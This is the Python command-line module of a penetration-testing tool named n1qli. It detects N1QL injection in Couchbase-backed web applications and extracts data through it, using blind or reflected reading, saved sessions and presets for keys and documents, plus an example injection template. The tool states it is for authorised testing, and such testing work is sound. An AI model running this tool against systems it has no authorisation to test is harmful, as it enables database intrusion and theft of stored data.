"""Command line: detect, ask, extract."""

import argparse
import json
import os
import sys

from . import __version__
from .detect import error_probe, find
from .extract import ExtractError, presets, read_value
from .httpc import Client
from . import reflect
from .oracle import Oracle, OracleError
from .target import MARKER, Target, TargetError


def say(text=""):
    print(text, file=sys.stderr, flush=True)


SESSION_FIELDS = ("template", "quote", "true_regex", "false_regex", "proxy", "insecure")


def load_session(args):
    """Fill in what the command line left out from the session saved by the last successful 'detect'."""
    if args.url or args.request or not os.path.isfile(args.session):
        return None
    try:
        with open(args.session, "r", encoding="utf-8") as handle:
            saved = json.load(handle)
    except (OSError, ValueError) as exc:
        raise TargetError(f"cannot read the saved session {args.session}: {exc}")
    for name in SESSION_FIELDS:
        if getattr(args, name, None) in (None, False):
            setattr(args, name, saved.get(name))
    args.saved_reflect = saved.get("reflect")
    return saved


def save_session(args, target, best):
    data = {"url": target.url, "method": target.method, "data": target.data, "headers": target.headers,
            "value": target.value, "raw": target.raw, "template": best["template"], "quote": best["quote"],
            "true_regex": args.true_regex, "false_regex": args.false_regex, "proxy": args.proxy,
            "insecure": args.insecure, "context": best["context"], "reflect": best.get("reflect")}
    descriptor = os.open(args.session, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(descriptor, "w", encoding="utf-8") as handle:
        json.dump(data, handle, indent=2)


def build_target(args):
    saved = load_session(args)
    args.session_loaded = bool(saved)
    if saved:
        say(f"using the saved session ({saved['method']} {saved['url'][:70]}, context: {saved.get('context', 'custom')})")
        return Target(saved["url"], saved["method"], saved["data"], saved["headers"], saved["value"], saved["raw"])
    headers = {}
    for item in args.header or []:
        if ":" not in item:
            raise TargetError(f"header '{item}' is not in the form Name: value")
        name, value = item.split(":", 1)
        headers[name.strip()] = value.strip()
    if args.cookie:
        headers["Cookie"] = args.cookie
    if args.request:
        target = Target.from_request_file(args.request, args.scheme, args.value, args.raw)
        target.headers.update(headers)
        return target
    if not args.url:
        raise TargetError("give the request with -u URL or -r FILE (or run 'detect' first: it saves the request "
                          "so later commands need no options)")
    return Target(args.url, args.method, args.data, headers, args.value, args.raw)


def build_client(args):
    return Client(rate=args.rate, timeout=args.timeout, proxy=args.proxy, insecure=args.insecure)


def get_oracle(args, target, client, quiet=False):
    """Use the given or saved template, or find a working context first."""
    if args.template:
        oracle = Oracle(target, client, args.template, args.quote or '"', args.true_regex, args.false_regex)
        if not oracle.calibrate():
            raise OracleError("true and false conditions look the same now. If the session is saved, the "
                              "application or your sign-in may have changed: run 'detect' again")
        return oracle
    if not quiet:
        say("looking for a working injection context...")
    found = [r for r in find(target, client, None, args.quote, args.true_regex, args.false_regex) if r["n1ql"]]
    if not found:
        raise OracleError("no N1QL injection found at the marked value: run 'detect' for details")
    if not quiet:
        say(f"using context: {found[0]['context']}")
    return found[0]["oracle"]


def cmd_detect(args):
    target, client = build_target(args), build_client(args)
    say(f"n1qli {__version__}: testing {target.method} {target.host} (value: '{target.value}')")
    baseline, notes = error_probe(target, client)
    if baseline.error:
        say(f"error: the target did not answer: {baseline.error}")
        return 2
    say(f"baseline answer: HTTP {baseline.status}, {len(baseline.body)} bytes")
    for note in notes:
        say(f"  note: {note}")
    say("trying injection contexts:")
    results = find(target, client, args.template, args.quote, args.true_regex, args.false_regex, log=say,
                   first_only=not args.all)
    confirmed = [r for r in results if r["n1ql"]]
    report = {"target": f"{target.method} {target.url}", "vulnerable": bool(confirmed), "error_notes": notes,
              "requests_sent": client.sent,
              "contexts": [{k: v for k, v in r.items() if k != "oracle"} for r in results]}
    say()
    if confirmed:
        best = confirmed[0]
        best["reflect"] = None if args.blind else reflect.find_channel(
            target, client, best["template"], best["quote"], baseline.text, args.reflect_field or [])
        report["fast_reading"] = bool(best["reflect"])
        say("RESULT: N1QL injection confirmed.")
        say(f"  context:  {best['context']}")
        say(f"  signal:   {best['signal']}")
        say(f"  template: {best['template']}")
        say("  reading:  " + (f"fast: the page shows query results, so a whole value is read in one request "
                              f"(through the field '{best['reflect']['field']}')" if best["reflect"] else
                              "one character at a time (the page does not show a row added to the query)"))
        if not args.no_save:
            save_session(args, target, best)
            say(f"  saved:    {args.session} (the request, including its headers: keep it private)")
            say("  next:     n1qli extract version      (no other options needed)")
        else:
            say("  next:     run 'extract version' with the same request options")
    elif results:
        say("RESULT: injected conditions are evaluated, but the engine does not answer like N1QL. "
            "This looks like SQL injection in another database.")
    else:
        say("RESULT: no injection found at the marked value." + (" The error notes above deserve a manual look."
                                                                if notes else ""))
    if args.json:
        print(json.dumps(report, indent=2))
    return 0 if confirmed else 1


def cmd_ask(args):
    target, client = build_target(args), build_client(args)
    answer = get_oracle(args, target, client).ask(args.condition)
    print("true" if answer else "false")
    return 0


def cmd_extract(args):
    target, client = build_target(args), build_client(args)
    oracle = get_oracle(args, target, client)
    table = presets(oracle.quote)
    if args.expr:
        expression = args.expr
    else:
        needs = {"count": ["keyspace"], "keys": ["keyspace"], "docs": ["keyspace"], "doc": ["keyspace", "key"]}
        missing = [n for n in needs.get(args.what, []) if not getattr(args, n)]
        if missing:
            raise TargetError(f"'{args.what}' needs --" + " and --".join(missing))
        expression = table[args.what][1](args)
    say(f"reading: {expression}")

    def progress(done, total):
        if sys.stderr.isatty():
            print(f"\r  {done}/{total} characters, {oracle.requests} requests", end="", file=sys.stderr, flush=True)

    def on_length(length):
        needed = length * 6
        rate = min(args.rate, 1000) if args.rate else 0
        took = f", about {_duration(needed / rate)} at {args.rate:g} requests per second" if rate else ""
        say(f"  {length} characters to read: about {needed} requests{took}"
            + (" (raise --rate to go faster)" if rate and needed / rate > 60 else ""))

    value, fast = None, False
    channel = None if args.blind else getattr(args, "saved_reflect", None)
    if channel is None and not args.blind and not getattr(args, "session_loaded", False):
        baseline = target.send(client, target.value)
        channel = None if baseline.error else reflect.find_channel(target, client, oracle.template, oracle.quote,
                                                                 baseline.text, args.reflect_field or [])
    if channel:
        try:
            value, fast = reflect.read_value(target, client, channel, expression, oracle.quote), True
        except ValueError as exc:
            raise ExtractError(str(exc) + ", or it is not allowed")
        except reflect.NoChannel as exc:
            say(f"  fast reading did not work for this value ({exc}): reading one character at a time")
    if not fast:
        value = read_value(oracle, expression, threads=args.threads, progress=progress, on_length=on_length)
        if sys.stderr.isatty():
            say()
    say("done: 1 request (fast reading)" if fast else f"done: {oracle.requests} requests")
    text = json.dumps(value, indent=2, ensure_ascii=False)
    if args.output:
        with open(args.output, "w", encoding="utf-8") as handle:
            handle.write(text + "\n")
        say(f"written to {args.output}")
    else:
        print(text)
    return 0


def _duration(seconds):
    return f"{int(seconds)} seconds" if seconds < 90 else f"{seconds / 60:.0f} minutes"


def main(argv=None):
    common = argparse.ArgumentParser(add_help=False)
    group = common.add_argument_group("request")
    group.add_argument("-u", "--url", help=f"URL; write {MARKER} where the tested value goes")
    group.add_argument("-X", "--method", help="HTTP method (default GET, or POST with --data)")
    group.add_argument("-d", "--data", help=f"request body; may contain {MARKER}")
    group.add_argument("-H", "--header", action="append", help="extra header 'Name: value' (repeatable)")
    group.add_argument("--cookie", help="Cookie header value")
    group.add_argument("-r", "--request", help=f"file with a raw HTTP request containing {MARKER}")
    group.add_argument("--scheme", default="https", choices=["http", "https"], help="scheme for -r (default https)")
    group.add_argument("--value", default="", help="a normal, valid value for the tested parameter (recommended: "
                       "one that returns data)")
    group.add_argument("--raw", action="store_true", help="do not URL-encode or JSON-escape the payload")
    group.add_argument("--session", default=".n1qli-session.json", help="file where 'detect' saves the request and "
                       "the working context, and where 'ask' and 'extract' read them (default: .n1qli-session.json)")
    group = common.add_argument_group("connection")
    group.add_argument("--rate", type=float, default=5.0, help="requests per second (default 5; 0 = no limit)")
    group.add_argument("--timeout", type=float, default=20.0)
    group.add_argument("--proxy", help="for example http://127.0.0.1:8080")
    group.add_argument("--insecure", action="store_true", help="do not verify TLS certificates")
    group = common.add_argument_group("injection")
    group.add_argument("--template", help="how to attach a condition, with {v} for the value and {c} for the "
                       "condition, for example \"{v}' AND ({c}) AND '1'='1\". Found automatically when omitted")
    group.add_argument("--quote", choices=["'", '"'], help="quote character to use inside conditions")
    group.add_argument("--blind", action="store_true", help="never use fast reading (UNION); always read one "
                       "character at a time")
    group.add_argument("--reflect-field", action="append", metavar="NAME", help="a result field the page displays, "
                       "to try for fast reading when it is not found automatically (repeatable)")
    group.add_argument("--true-regex", help="pattern that appears only when the condition is true")
    group.add_argument("--false-regex", help="pattern that appears only when the condition is false")

    parser = argparse.ArgumentParser(prog="n1qli", description="Detect and prove N1QL (SQL++) injection in "
                                     "applications backed by Couchbase. Read-only. Use only on systems you are "
                                     "authorised to test.")
    parser.add_argument("--version", action="version", version=__version__)
    sub = parser.add_subparsers(dest="command", required=True)

    p = sub.add_parser("detect", parents=[common], help="check whether the marked value is injectable")
    p.add_argument("--all", action="store_true", help="try every context, not only until the first that works")
    p.add_argument("--json", action="store_true", help="print the result as JSON")
    p.add_argument("--no-save", action="store_true", help="do not write the session file")
    p.set_defaults(func=cmd_detect)

    p = sub.add_parser("ask", parents=[common], help="evaluate one N1QL condition: prints true or false")
    p.add_argument("condition", help="for example \"LENGTH(VERSION()) > 3\"")
    p.set_defaults(func=cmd_ask)

    names = presets('"')
    p = sub.add_parser("extract", parents=[common], help="read data through the injection",
                       formatter_class=argparse.RawDescriptionHelpFormatter,
                       epilog="what to read:\n" + "\n".join(f"  {k:<10} {v[0]}" for k, v in names.items()))
    p.add_argument("what", nargs="?", choices=list(names), help="what to read (see the list below)")
    p.add_argument("--expr", help="any N1QL expression to read instead")
    p.add_argument("--keyspace", help="bucket or bucket.scope.collection")
    p.add_argument("--key", help="document key")
    p.add_argument("--where", help="filter for 'docs', for example \"d.type = 'user'\"")
    p.add_argument("--limit", type=int, default=10)
    p.add_argument("--offset", type=int, default=0)
    p.add_argument("--threads", type=int, default=1, help="parallel requests (default 1); the rate limit still applies")
    p.add_argument("-o", "--output", help="write the result to this file")
    p.set_defaults(func=cmd_extract)

    args = parser.parse_args(argv)
    if args.command == "extract" and not args.what and not args.expr:
        parser.error("extract: say what to read (for example 'version') or give --expr")
    try:
        return args.func(args)
    except (TargetError, OracleError, ExtractError) as exc:
        say(f"error: {exc}")
        return 2
    except KeyboardInterrupt:
        say("\nstopped")
        return 130
